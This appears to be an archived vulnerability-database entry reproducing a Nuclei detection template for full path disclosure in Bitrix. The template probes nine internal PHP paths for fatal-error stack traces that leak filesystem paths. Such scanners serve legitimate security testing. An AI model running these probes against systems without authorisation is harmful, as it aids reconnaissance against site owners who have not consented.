---
title: 'bitrix-fpd: Bitrix Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: bitrix
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/bitrix-fpd.yaml
biupoc_url: https://poc.biu.life/ti/57pTC53N9JB4Mc330kGSOpifeC3449k5V5bhqjdqlLU1VcmoOFmrTMixb84iBZA0OR6995xg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/bitrix-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/bitrix-path-disclosure_28439
- https://s4e.io/tools/bitrix-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20511137650
- https://changes.detectify.com/en/now-testing-for-the-following-vulnerabilities-0S8ISMh5
- https://cve.imfht.com/poc_detail/c6d2934a683a1f9a50454dda8d6287f9ed277e47
- https://exchange.xforce.ibmcloud.com/vulnerabilities/21019
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://t3rry1ng.com/blog/nuclei-poc-2026-01-19
---

# bitrix-fpd: Bitrix Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/57pTC53N9JB4Mc330kGSOpifeC3449k5V5bhqjdqlLU1VcmoOFmrTMixb84iBZA0OR6995xg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：bitrix
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detected Full Path Disclosure (FPD) in Bitrix by sending requests request to specific paths and identifying fatal error stack traces that leaked absolute filesystem paths.

## PoC

```yaml
id: bitrix-fpd

info:
  name: Bitrix Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    Detected Full Path Disclosure (FPD) in Bitrix by sending requests request to specific paths and identifying fatal error stack traces that leaked absolute filesystem paths.
  reference:
    - https://www.bitrix24.in/tools/crm/
  metadata:
    max-request: 9
    verified: true
    shodan-query: html:"/bitrix/"
  tags: debug,bitrix,fpd,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    redirects: true
    matchers:
      - type: word
        part: response
        words:
          - "Bitrix Site Manager"
          - "/bitrix/"
        condition: or
        internal: true

  - method: GET
    path:
      - '{{BaseURL}}/?USER_FIELD_MANAGER=1'
      - '{{BaseURL}}/bitrix/admin/restore_export.php'
      - '{{BaseURL}}/bitrix/admin/tools_index.php'
      - '{{BaseURL}}/bitrix/bitrix.php'
      - '{{BaseURL}}/bitrix/modules/main/ajax_tools.php'
      - '{{BaseURL}}/bitrix/php_interface/after_connect_d7.php'
      - '{{BaseURL}}/bitrix/themes/.default/.description.php'
      - '{{BaseURL}}/bitrix/components/bitrix/main.ui.selector/templates/.default/template.php'
      - '{{BaseURL}}/bitrix/components/bitrix/forum.user.profile.edit/templates/.default/interface.php'

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains_all(body, "bitrix", "Fatal error")'
        condition: and
# digest: 490a004630440220352d5d731f7ed1a75ce08925e64310e1450bd167f370cb190f9afd71ef01b7aa0220554d7059e2fd42cb7123d7a4c4b1b17c8578fd8e54df2757e73fd55c5d18e0db:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_bitrix-fpd-bitrix-path-disclosure.yaml`](../../pocs/2026/2026_bitrix-fpd-bitrix-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/bitrix-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/bitrix-path-disclosure_28439
- https://s4e.io/tools/bitrix-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20511137650
- https://changes.detectify.com/en/now-testing-for-the-following-vulnerabilities-0S8ISMh5
- https://cve.imfht.com/poc_detail/c6d2934a683a1f9a50454dda8d6287f9ed277e47
- https://exchange.xforce.ibmcloud.com/vulnerabilities/21019
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://t3rry1ng.com/blog/nuclei-poc-2026-01-19
